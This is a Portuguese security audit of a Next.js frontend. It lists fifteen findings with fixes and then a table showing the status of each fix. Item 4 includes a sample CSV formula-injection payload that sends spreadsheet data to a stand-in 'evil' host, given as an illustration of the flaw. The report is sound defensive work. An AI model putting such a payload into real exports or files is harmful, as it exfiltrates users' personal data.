# Relatório de Vulnerabilidades — Sinapse (frontend)

- **Data:** 2026-11-16
- **Branch analisada:** `feature/orcamentos-cards-mensais` (commit `76c3983`)
- **Escopo:** repositório do frontend Next.js 16 / React 19 (App Router, 100% client-side). O backend REST (`NEXT_PUBLIC_API_URL`) **não** está neste repositório. Os itens que dependem dele estão marcados como **"verificar no backend"**.
- **Método:** revisão manual do código (`app/`, `components/`, `lib/`), da configuração (`next.config.mjs`, `.gitignore`, `.vscode/`) e `npm audit --omit=dev`.

## Resumo

| # | Severidade | Vulnerabilidade | Local |
|---|---|---|---|
| 1 | 🔴 Crítica | Next.js 16.1.7 com advisories críticos e altos (RCE, SSRF, DoS, bypass) | `package.json` |
| 2 | 🟠 Alta | Access token **e refresh token** em `sessionStorage`, sem CSP: qualquer XSS leva ao sequestro da sessão | `lib/auth-context.tsx:1012-1045` |
| 3 | 🟠 Alta* | Autorização (RBAC) e isolamento de tenant feitos apenas no cliente | `lib/tenant-permissions.ts`, `app/dashboard/configuracoes/page.tsx` |
| 4 | 🟡 Média | CSV/Formula Injection nas exportações (orçamentos e ligações) | `lib/budget-export.ts:36`, `lib/calls-export.ts:22` |
| 5 | 🟡 Média | Ausência de headers de segurança (CSP, X-Frame-Options, HSTS, etc.) | `next.config.mjs` |
| 6 | 🟡 Média | Recalcular KPIs (`POST /kpis/*/refresh`) liberado para qualquer perfil e qualquer período | `components/section-cards.tsx:238`, `components/gerencia-section-cards.tsx:801` |
| 7 | 🟡 Média | Logout não revoga o refresh token no servidor | `lib/auth-context.tsx:1061` |
| 8 | 🔵 Baixa | Exportação de ligações sem limite de páginas (loop ilimitado) | `lib/fetch-all-calls-drilldown.ts` |
| 9 | 🔵 Baixa | Fallback da API para `http://localhost:3000` e nenhuma exigência de HTTPS | `lib/api.ts:8` |
| 10 | 🔵 Baixa | Parâmetros de path não codificados (`/tenant-users/${userId}`) | `lib/api.ts:145`, `lib/api.ts:261` |
| 11 | 🔵 Baixa | Mensagens de erro do backend exibidas sem tratamento | `components/login-form.tsx`, `components/configuracoes/*` |
| 12 | 🔵 Baixa | Sem política de senha no cadastro/edição de usuários | `components/configuracoes/tenant-users-section.tsx:165` |
| 13 | 🔵 Baixa | Artefatos de build (`dev/`, 142 arquivos com source maps e trace) versionados | `dev/` |
| 14 | ⚪ Info | Dependências transitivas com advisories (postcss, sharp, nanoid, zod, source-map-js) | `package-lock.json` |
| 15 | ⚪ Info | MCP de dev executa `npx shadcn@latest` sem versão fixa | `.vscode/mcp.json` |

\* Alta se o backend não aplicar as mesmas regras. Ver item 3.

**Critério de severidade:**
- **Crítica:** exploração remota sem autenticação, com impacto de RCE ou comprometimento total.
- **Alta:** comprometimento de conta/sessão ou acesso indevido a dados de outros usuários/tenants.
- **Média:** exige uma condição adicional (usuário interagir, outro bug, perfil autenticado) ou o impacto é limitado.
- **Baixa:** hardening, defesa em profundidade ou impacto mínimo.
- **Info:** observação sem risco direto identificado.

---

## 🔴 Crítica

### 1. Next.js 16.1.7 vulnerável

`npm audit` classifica o pacote `next@16.1.7` como **crítico**, com mais de 30 advisories. A correção está em **`next@16.4.6`** (sem breaking change de major). Os mais relevantes para este projeto:

| Advisory | Impacto | Aplicável aqui? |
|---|---|---|
| [GHSA-p293-qw3h-jr36](https://github.com/advisories/GHSA-p293-qw3h-jr36) | RCE sem autenticação em servidores **Windows** | Sim, se o deploy for em Windows |
| [GHSA-2xp9-vwfh-vxw4](https://github.com/advisories/GHSA-2xp9-vwfh-vxw4) / [GHSA-2464-fhr4-w9xw](https://github.com/advisories/GHSA-2464-fhr4-w9xw) | RCE na Image Optimization API (AVIF/SVG) | O endpoint `/_next/image` existe por padrão, mesmo sem uso de `next/image` |
| [GHSA-cjq9-62q9-8jv4](https://github.com/advisories/GHSA-cjq9-62q9-8jv4) | SSRF na Image Optimization | Mesmo caso acima |
| [GHSA-q4gf-8mx6-v5v3](https://github.com/advisories/GHSA-q4gf-8mx6-v5v3) / [GHSA-8h8q-6873-q5fj](https://github.com/advisories/GHSA-8h8q-6873-q5fj) | DoS em Server Components | Sim, todo app App Router |
| [GHSA-wfc6-r584-vfw7](https://github.com/advisories/GHSA-wfc6-r584-vfw7) / [GHSA-mcj8-r9mp-w47p](https://github.com/advisories/GHSA-mcj8-r9mp-w47p) | Cache poisoning (troca de conteúdo entre usuários) | Sim, se houver CDN/cache na frente |
| [GHSA-39w2-rjm5-chcv](https://github.com/advisories/GHSA-39w2-rjm5-chcv) | Vazamento de informação pelo endpoint MCP do dev server | Só se o `next dev` ficar exposto na rede |

Os advisories de bypass de middleware/proxy não se aplicam hoje, porque o projeto não tem `middleware.ts`/`proxy.ts`. Passam a se aplicar se esse arquivo for adicionado (ver item 3).

**Correção:**
```bash
npm install next@16.4.6 eslint-config-next@16.4.6
npm audit --omit=dev
```
Se `/_next/image` não for usado, desative-o com `images: { unoptimized: true }` em `next.config.mjs`.

---

## 🟠 Alta

### 2. Tokens em `sessionStorage` sem CSP

`lib/auth-context.tsx` grava a sessão inteira (`accessToken`, `refreshToken`, `user`, `tenantRole`) em `sessionStorage["sinapse_session"]`. Qualquer JavaScript que rode na origem consegue lê-la: um XSS, uma dependência npm comprometida ou uma extensão de navegador. Como o **refresh token** também fica lá e a aplicação renova tokens sozinha, o atacante mantém acesso **depois** que o access token expira, até o refresh token ser invalidado (e hoje não há revogação, ver item 7).

Não há CSP (item 5) para reduzir o impacto de um XSS. O React escapa o conteúdo renderizado e não encontrei XSS direto no código. Mesmo assim, este é o ponto de maior impacto caso qualquer XSS apareça.

**Correção (em ordem de preferência):**
1. Mover o refresh token (de preferência os dois tokens) para **cookie `HttpOnly; Secure; SameSite=Strict`** emitido pelo backend, com `/auth/refresh` lendo o cookie. Como o cookie passa a ser enviado automaticamente, adicionar proteção CSRF (SameSite=Strict + verificação de `Origin`).
2. Alternativa mínima: manter o access token só em memória (estado React), deixar o refresh token em cookie HttpOnly e reidratar a sessão chamando `/auth/refresh` ao carregar a página.
3. Aplicar CSP restritiva (item 5).

### 3. RBAC e isolamento de tenant feitos apenas no cliente (verificar no backend)

- O acesso a `/dashboard/configuracoes` e a escolha de quem pode gerenciar usuários/colaboradores são decididos por `canManageTenantUsers` / `canManageEmployees` a partir de `session.tenantRole`, que vem do `sessionStorage` e pode ser editado pelo usuário.
- Todas as páginas do dashboard são `"use client"` e só fazem `router.replace("/login")` quando não há sessão. Não existe `middleware.ts`/`proxy.ts`.
- O tenant é enviado pelo cliente no header `X-Tenant-Id`, e o login sempre usa `res.tenants[0]`.

Isso só é aceitável se o **backend** validar, em toda rota, que:
- o usuário do JWT tem **membership ativa** no tenant do `X-Tenant-Id` (senão há IDOR entre tenants);
- o **papel** permite a operação. Por exemplo, um `VIEWER` que chama `POST /tenant-users` ou `PATCH /tenant-users/:id` direto com o próprio token deve receber `403`;
- um `ADMIN` não consegue promover alguém (ou a si mesmo) a `OWNER`, nem alterar/desativar um `OWNER`;
- `userId`/`employeeId` pertencem ao tenant atual.

**Teste rápido:** logar como `VIEWER`, copiar o token do `sessionStorage` e chamar `GET /tenant-users`, `POST /tenant-users` e `PATCH /companies/current/employees/:id` com `curl`. Repetir trocando o `X-Tenant-Id` por um tenant do qual o usuário não faz parte. Qualquer resposta `2xx` é uma vulnerabilidade **Alta/Crítica** no backend.

---

## 🟡 Média

### 4. CSV/Formula Injection nas exportações

`escapeCsvValue` só trata `;`, `"` e quebras de linha. Valores vindos do ERP/PABX, como `customerName`, `sellerName`, `employeeName`, `callerNumber` e `branchName`, vão para o CSV sem neutralizar caracteres iniciais `=`, `+`, `-`, `@`, `\t` e `\r`. Se um cliente for cadastrado com nome `=HYPERLINK("https://evil/?x="&A2;"Clique")` ou com fórmulas DDE, o Excel/LibreOffice as executa quando um gestor abre o arquivo exportado. O CSV de orçamentos também contém **CPF/CNPJ**, o que aumenta o impacto de exfiltração (LGPD).

**Correção** (em `lib/budget-export.ts` e `lib/calls-export.ts`, de preferência em um helper compartilhado):
```ts
function escapeCsvValue(value: string) {
  let v = value
  if (/^[=+\-@\t\r]/.test(v)) v = `'${v}`
  if (/[;"\r\n]/.test(v)) return `"${v.replace(/"/g, '""')}"`
  return v
}
```
Atenção: números de telefone com `+55...` passarão a ser prefixados com `'`. Isso é o esperado, e o Excel exibe o valor normalmente.

### 5. Ausência de headers de segurança

`next.config.mjs` está vazio. Faltam:

- `Content-Security-Policy`: reduz o impacto de XSS (item 2);
- `X-Frame-Options: DENY` / `frame-ancestors 'none'`: impede clickjacking nas telas de gestão de usuários;
- `Strict-Transport-Security`;
- `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, `Permissions-Policy`.

**Correção (ponto de partida):**
```js
const api = process.env.NEXT_PUBLIC_API_URL
const securityHeaders = [
  { key: "Content-Security-Policy", value: [
      "default-src 'self'",
      "script-src 'self' 'unsafe-inline'", // trocar por nonce quando possível
      "style-src 'self' 'unsafe-inline'",
      "img-src 'self' data: blob:",
      "font-src 'self'",
      `connect-src 'self' ${api}`,
      "frame-ancestors 'none'",
      "base-uri 'self'",
      "form-action 'self'",
    ].join("; ") },
  { key: "X-Frame-Options", value: "DENY" },
  { key: "X-Content-Type-Options", value: "nosniff" },
  { key: "Referrer-Policy", value: "strict-origin-when-cross-origin" },
  { key: "Strict-Transport-Security", value: "max-age=63072000; includeSubDomains" },
  { key: "Permissions-Policy", value: "camera=(), microphone=(), geolocation=()" },
]
const nextConfig = {
  poweredByHeader: false,
  async headers() { return [{ source: "/:path*", headers: securityHeaders }] },
}
export default nextConfig
```

### 6. Recalcular KPIs liberado para qualquer perfil (verificar no backend)

O botão de atualizar KPIs dispara em paralelo `POST /kpis/budgets/refresh`, `/kpis/sales/refresh` e `/kpis/calls/refresh` com o período escolhido pelo usuário. Não há checagem de papel nem limite de intervalo. Um `VIEWER`, ou um script com o token dele, pode pedir recálculos de anos inteiros repetidamente e esgotar CPU/DB do backend e do ERP de origem.

**Correção:** no backend, restringir a `OWNER`/`ADMIN`/`MANAGER`, limitar o intervalo (ex.: 93 dias), aplicar rate limit por tenant e enfileirar com deduplicação. No frontend, esconder o botão para quem não tem permissão.

### 7. Logout não revoga o refresh token (verificar no backend)

O `logout()` só limpa o estado local. A API documentada (`docs/api/rest-api.md`) não tem `POST /auth/logout`. Um refresh token vazado (item 2) continua válido após o logout, durante todo o seu tempo de vida.

**Correção:** criar `POST /auth/logout` que invalida o refresh token (denylist ou rotação com família de tokens e detecção de reuso). Chamar esse endpoint no `logout()`. Revogar também os tokens quando a senha for alterada ou o usuário/membership for desativado.

---

## 🔵 Baixa

### 8. Exportação de ligações sem limite

`fetchAllCallsDrilldown` itera até `totalPages` informado pelo servidor, sem teto. Um período grande gera centenas de requisições sequenciais e acumula tudo em memória no navegador. **Correção:** limitar (ex.: 50 mil linhas / 500 páginas) e avisar o usuário, ou gerar o CSV no backend.

### 9. API em HTTP / fallback para localhost

`API_BASE = process.env.NEXT_PUBLIC_API_URL ?? "http://localhost:3000"`. Se a variável faltar no build de produção, o app tenta falar com `localhost:3000` (a mesma porta do Next). Nada impede uma URL `http://` em produção, o que exporia tokens e senhas em trânsito. **Correção:** quebrar o build quando a variável estiver ausente e validar `https://` quando `NODE_ENV === "production"`.

### 10. Parâmetros de path sem `encodeURIComponent`

`/tenant-users/${userId}` e `/companies/current/employees/${employeeId}` interpolam valores sem codificação. Hoje esses IDs vêm da própria API, então o risco é baixo. Mesmo assim, um ID com `../` ou `?` poderia redirecionar a requisição para outra rota com o token do usuário. **Correção:** `encodeURIComponent(userId)`.

### 11. Mensagens de erro do backend exibidas cruas

`err.message` da API aparece direto no login e nos toasts de configurações. O React escapa o texto, então não há XSS, mas mensagens internas (stack traces, detalhes de SQL, "usuário não existe" vs. "senha errada") podem vazar informação. O login já trata `401` com uma mensagem genérica. **Correção:** mapear status para mensagens fixas e só exibir `message` de uma lista de erros conhecidos. No backend, garantir que `/auth/login` responde igual para usuário inexistente e senha errada, e aplicar rate limit/lockout (não há nenhum controle de força bruta no cliente).

### 12. Sem política de senha na criação de usuários

`tenant-users-section.tsx` só exige senha não vazia. **Correção:** validar no backend (mínimo de 12 caracteres e checagem contra senhas vazadas) e espelhar a regra no formulário. O link "Esqueceu a senha?" (`href="#"`) não faz nada. Quando for implementado, use tokens de uso único com expiração curta.

### 13. Artefatos de build versionados

A pasta `dev/` (142 arquivos: chunks, source maps, `trace`, `logs/next-development.log`, cache do Turbopack) foi commitada no `initial commit` e não está no `.gitignore`. Não encontrei segredos nela, mas os arquivos expõem a estrutura interna, aumentam o repositório e podem acabar vazando variáveis de ambiente em builds futuros. **Correção:** adicionar `/dev/` ao `.gitignore` e rodar `git rm -r --cached dev`.

---

## ⚪ Informativo

### 14. Dependências transitivas

`npm audit --omit=dev`: 1 crítica (next), 5 altas, 1 moderada.
- `postcss`, `sharp`: vêm do próprio `next` e são corrigidos com `next@16.4.6`.
- `zod` (<4.6.6, exaustão de memória): dependência direta, atualizar com `npm i zod@latest`.
- `nanoid`, `source-map-js`, `baseline-browser-mapping`: correção via `npm audit fix`.

Recomenda-se rodar `npm audit` no CI e ativar Dependabot/Renovate.

### 15. `npx shadcn@latest` no MCP do VS Code

`.vscode/mcp.json` executa a versão mais recente do pacote a cada inicialização. Se o pacote for comprometido, o código malicioso roda na máquina do desenvolvedor. **Correção:** fixar a versão (`shadcn@4.1.0`).

---

## Pontos positivos

- Nenhum segredo, chave ou credencial no repositório. `.env.local` está no `.gitignore` e nunca foi commitado.
- Nenhum `dangerouslySetInnerHTML` com dados dinâmicos. O único uso (`components/ui/chart.tsx`) recebe configurações estáticas.
- Query strings montadas com `URLSearchParams`, o que codifica os valores corretamente.
- Tokens em `sessionStorage` (escopo da aba) em vez de `localStorage`, e a sessão expira no cliente.
- Downloads de CSV via `Blob` com `revokeObjectURL`.

## Plano de ação sugerido

1. **Imediato:** atualizar `next` para 16.4.6 e `zod`; executar o teste do item 3 contra o backend.
2. **Curto prazo:** headers de segurança/CSP (5), correção do CSV (4), restrição do recálculo de KPIs (6).
3. **Médio prazo:** migrar tokens para cookie HttpOnly + endpoint de logout com revogação (2, 7).
4. **Higiene:** itens 8–15.

## Estado das correções — 17/11/2026

| Item | Status | Evidência |
|---|---|---|
| 1. Next.js | ✅ Corrigido | Next.js e eslint-config-next fixados em 16.4.6. A auditoria das dependências de produção do frontend retornou zero. |
| 2. Tokens no navegador | ✅ Corrigido | Access token em memória. Refresh em cookie HttpOnly, Secure e SameSite=Strict. Chrome confirmou a reidratação em duas abas e a renovação automática. |
| 3. Permissões e isolamento | ✅ Corrigido | O backend verifica usuário e vínculo ativos, escopo do tenant e papéis nas rotas sensíveis. Testes locais cobrem bloqueios para VIEWER, acesso entre tenants e hierarquia de OWNER. |
| 4. Fórmulas no CSV | ✅ Corrigido | Orçamentos e ligações usam o mesmo escape. O Excel importou uma expressão e um número internacional como texto. |
| 5. Headers | ✅ Corrigido | CSP com nonce por requisição, HSTS em produção e demais headers do plano. As páginas do build local foram servidas com nonce correspondente aos scripts. |
| 6. Recálculo de KPIs | ✅ Corrigido | OWNER, ADMIN e MANAGER podem recalcular. Período máximo de 93 dias e 12 solicitações por minuto por tenant somando as três rotas. |
| 7. Logout | ✅ Corrigido | O logout revoga a família atual, limpa o cookie e sincroniza as abas. Reuso após rotação revoga a família. O backend invalida todas as sessões após troca de senha ou desativação de conta ou vínculo. |
| 8. Exportação de ligações | ✅ Corrigido | 500 páginas e 50.000 linhas por exportação. A interface explica como reduzir a seleção. |
| 9. URL da API | ✅ Corrigido | Produção exige uma URL HTTPS explícita. O desenvolvimento usa API na porta 3000 e painel na porta 3001. |
| 10. Segmentos de rota | ✅ Corrigido | IDs de usuários e colaboradores são codificados antes de entrar na URL. Segmentos vazios, `.` e `..` são rejeitados. |
| 11. Mensagens de erro | ✅ Corrigido | A interface usa mensagens locais conhecidas e fallback genérico. O login apresenta a mesma mensagem para credenciais inválidas. O backend limita tentativas de login. |
| 12. Política de senha | ✅ Corrigido | Criação e alteração exigem de 12 a 128 caracteres e rejeitam senhas comuns e o identificador do e-mail. |
| 13. Artefatos versionados | ✅ Corrigido | `dev/` foi removido do índice e adicionado ao ignore, com os arquivos locais preservados. |
| 14. Dependências transitivas | ⏳ Parcial | Frontend de produção com zero alertas. A auditoria completa ainda sinaliza `picomatch` em ferramentas de desenvolvimento. O backend recebeu `multer` 2.5.0 e ainda tem dois apontamentos moderados associados ao NestJS 10. |
| 15. MCP shadcn | ✅ Corrigido | O VS Code usa a instalação local de `shadcn` 4.23.0 do lockfile. `npx --no` impede a instalação automática. |

### Verificação local e implantação

- O teste integrado usou Chrome, backend Nest e PostgreSQL isolado. As rotas principais do painel abriram, a renovação manteve a sessão e o logout removeu a família de tokens do banco.
- O build passou no frontend e no backend. O frontend passou na checagem de tipos e nos 77 testes. O backend passou em 582 dos 583 testes.
- A comparação do ESLint com o HEAD original apontou os mesmos 19 erros preexistentes em hooks. A suíte do backend ainda tem o teste preexistente que espera um frontend embutido que foi movido para este repositório.
- O CI foi configurado com `npm audit --omit=dev --audit-level=high` e o repositório recebeu a configuração do Dependabot. A execução remota depende da publicação dos commits.
- A implantação coordenada depende das migrações SQL do backend, da origem HTTPS do painel em `CORS_ALLOWED_ORIGINS` e de `NEXT_PUBLIC_API_URL` em HTTPS no build do frontend. As verificações em homologação e produção ainda estão pendentes.
- O limite de recálculo e os demais limites do backend usam armazenamento por instância. Implantações com múltiplas réplicas precisam de armazenamento compartilhado para impor um limite único.
